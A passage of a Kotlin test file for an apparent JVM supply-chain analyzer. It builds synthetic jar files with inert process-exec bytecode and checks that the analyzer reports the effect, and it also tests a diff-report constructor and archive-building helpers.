                cb.withSuperclass(ClassDesc.ofInternalName("com/lib/internal/Base"))
            }
        val modInfo =
            cf.build(ClassDesc.ofInternalName("module-info")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_MODULE)
                cb.with(
                    ModuleAttribute.of(ModuleDesc.of("com.lib")) { mb ->
                        mb.exports(ModuleExportInfo.of(PackageDesc.of("com.lib.api"), 0))
                        mb.opens(ModuleOpenInfo.of(PackageDesc.of("com.lib.open"), 0))
                    },
                )
            }
        val libJarBytes =
            buildJarBytes(
                mapOf(
                    "META-INF/MANIFEST.MF" to "Manifest-Version: 1.0\r\n\r\n".toByteArray(StandardCharsets.UTF_8),
                    "module-info.class" to modInfo,
                    "com/lib/internal/Base.class" to baseCls,
                    "com/lib/api/Sub.class" to subCls,
                ),
            )
        val libJarPath = tmp.resolve("inherited-api-1.0.0.jar")
        Files.write(libJarPath, libJarBytes)
        val libManifest = LibrarySbobGenerator.analyzeLibraryJar(libJarPath)
        assertTrue(JvmEffect.JVM_EFFECT_PROCESS_EXEC in libManifest.ceilingEffects)
        assertTrue("com/lib/open" in libManifest.exportedPackages)
    }

    @Test
    fun `LibrarySbobGenerator includes inherited default methods from non-exported interfaces`(
        @TempDir tmp: Path,
    ) {
        val cf = ClassFile.of()
        val modInfo =
            cf.build(ClassDesc.ofInternalName("module-info")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_MODULE)
                cb.with(
                    ModuleAttribute.of(ModuleDesc.of("com.lib")) { mb ->
                        mb.exports(ModuleExportInfo.of(PackageDesc.of("com.lib.api"), 0))
                    },
                )
            }
        val defaultIfaceCls =
            cf.build(ClassDesc.ofInternalName("com/lib/internal/DefaultIface")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_PUBLIC or ClassFile.ACC_INTERFACE or ClassFile.ACC_ABSTRACT)
                cb.withMethodBody("runDefault", ConstantDescs.MTD_void, ClassFile.ACC_PUBLIC) { code ->
                    code
                        .aconst_null()
                        .invokevirtual(
                            ClassDesc.ofInternalName("java/lang/ProcessBuilder"),
                            "start",
                            MethodTypeDesc.ofDescriptor("()Ljava/lang/Process;"),
                        ).pop()
                        .return_()
                }
            }
        val ifaceImplCls =
            cf.build(ClassDesc.ofInternalName("com/lib/api/IfaceImpl")) { cb ->
                cb.withVersion(69, 0)
                cb.withFlags(ClassFile.ACC_PUBLIC)
                cb.withInterfaceSymbols(ClassDesc.ofInternalName("com/lib/internal/DefaultIface"))
            }
        val ifaceJarBytes =
            buildJarBytes(
                mapOf(
                    "META-INF/MANIFEST.MF" to "Manifest-Version: 1.0\r\n\r\n".toByteArray(StandardCharsets.UTF_8),
                    "module-info.class" to modInfo,
                    "com/lib/internal/DefaultIface.class" to defaultIfaceCls,
                    "com/lib/api/IfaceImpl.class" to ifaceImplCls,
                ),
            )
        val ifaceJarPath = tmp.resolve("inherited-default-iface-1.0.0.jar")
        Files.write(ifaceJarPath, ifaceJarBytes)
        val ifaceManifest = LibrarySbobGenerator.analyzeLibraryJar(ifaceJarPath)
        assertTrue(JvmEffect.JVM_EFFECT_PROCESS_EXEC in ifaceManifest.ceilingEffects)
    }

    @Test
    fun `XrayDiffReport 12-arg binary-compatibility constructor preserves fields and defaults readiness diff`() {
        val gap = XrayGuaranteeGap(XrayGuaranteeGapCode.UNANALYZED_ARTIFACT, XrayGuaranteeGapSeverity.INCOMPLETE, "a.jar", "bad", "bad")
        val artDiff = XrayArtifactDiff(id = "com.a:a", status = XrayArtifactDiffStatus.ADDED, location = "a.jar")
        val report =
            XrayDiffReport(
                "base",
                "cand",
                XrayCompleteness.COMPLETE_WITH_STATIC_LIMITATIONS,
                XrayCompleteness.PARTIAL_UNVERIFIED,
                true,
                0,
                1,
                null,
                listOf(gap),
                listOf(gap),
                listOf(artDiff),
                3,
            )
        assertEquals("base", report.baselineSubject)
        assertEquals("cand", report.candidateSubject)
        assertTrue(report.completenessRegressed)
        assertEquals(0, report.baselineUnanalyzedCount)
        assertEquals(1, report.candidateUnanalyzedCount)
        assertNull(report.imagePostureDiff)
        assertEquals(listOf(gap), report.addedGlobalGaps)
        assertEquals(listOf(gap), report.candidateGuaranteeGaps)
        assertEquals(listOf(artDiff), report.artifactDiffs)
        assertEquals(3, report.unchangedArtifactCount)
        assertTrue(report.readinessDiffs.isEmpty())
        assertFalse(report.nonJvmFileCountEscalated)
        assertFalse(report.hasReadinessRegression)
        assertTrue(report.hasEscalation)
    }

    private fun jarWithResources(
        target: Path,
        resources: Map<String, String>,
    ): Path {
        Files.write(target, jarWithResourcesBytes(resources))
        return target
    }

    private fun jarWithResourcesBytes(resources: Map<String, String>): ByteArray = buildJarBytes(resources.mapValues { it.value.toByteArray(StandardCharsets.UTF_8) })

    private fun buildJarBytes(entries: Map<String, ByteArray>): ByteArray =
        ByteArrayOutputStream()
            .also { baos ->
                JarOutputStream(baos).use { jos ->
                    for ((path, content) in entries) {
                        jos.putNextEntry(JarEntry(path))
                        jos.write(content)
                        jos.closeEntry()
                    }
                }
            }.toByteArray()

    private fun inMemoryBlobSource(blobs: Map<String, ByteArray>): OciManifestSelector.ArchiveBlobSource =
        object : OciManifestSelector.ArchiveBlobSource {
            override fun exists(normalizedPath: String): Boolean = normalizedPath in blobs

            override fun readText(
                normalizedPath: String,
                maxBytes: Long,
            ): String? = blobs[normalizedPath]?.toString(StandardCharsets.UTF_8)

            override fun openStream(normalizedPath: String): InputStream = ByteArrayInputStream(blobs[normalizedPath] ?: error("Missing blob $normalizedPath"))

            override fun deleteIfStaged(normalizedPath: String) = Unit
        }

    private fun buildTarBytes(vararg entries: Pair<String, ByteArray>): ByteArray {
        val out = ByteArrayOutputStream()
        for ((path, data) in entries) {
            val header = ByteArray(512)
            path.toByteArray(StandardCharsets.UTF_8).copyInto(header, 0)
            "0000644\u0000".toByteArray(StandardCharsets.US_ASCII).copyInto(header, 100)
            "0000000\u0000".toByteArray(StandardCharsets.US_ASCII).copyInto(header, 108)
            "0000000\u0000".toByteArray(StandardCharsets.US_ASCII).copyInto(header, 116)
            val sizeOctal = data.size.toString(8).padStart(11, '0') + "\u0000"
            sizeOctal.toByteArray(StandardCharsets.US_ASCII).copyInto(header, 124)
            "00000000000\u0000".toByteArray(StandardCharsets.US_ASCII).copyInto(header, 136)
            header.fill(' '.code.toByte(), 148, 156)
            header[156] = '0'.code.toByte()
            "ustar\u000000".toByteArray(StandardCharsets.US_ASCII).copyInto(header, 257)
            val sum = header.sumOf { it.toInt() and 0xFF }
            (sum.toString(8).padStart(6, '0') + "\u0000 ").toByteArray(StandardCharsets.US_ASCII).copyInto(header, 148)
            out.write(header)
            out.write(data)
            val pad = (512 - (data.size % 512)) % 512
            if (pad > 0) out.write(ByteArray(pad))
        }
        out.write(ByteArray(1024))
        return out.toByteArray()
    }
}
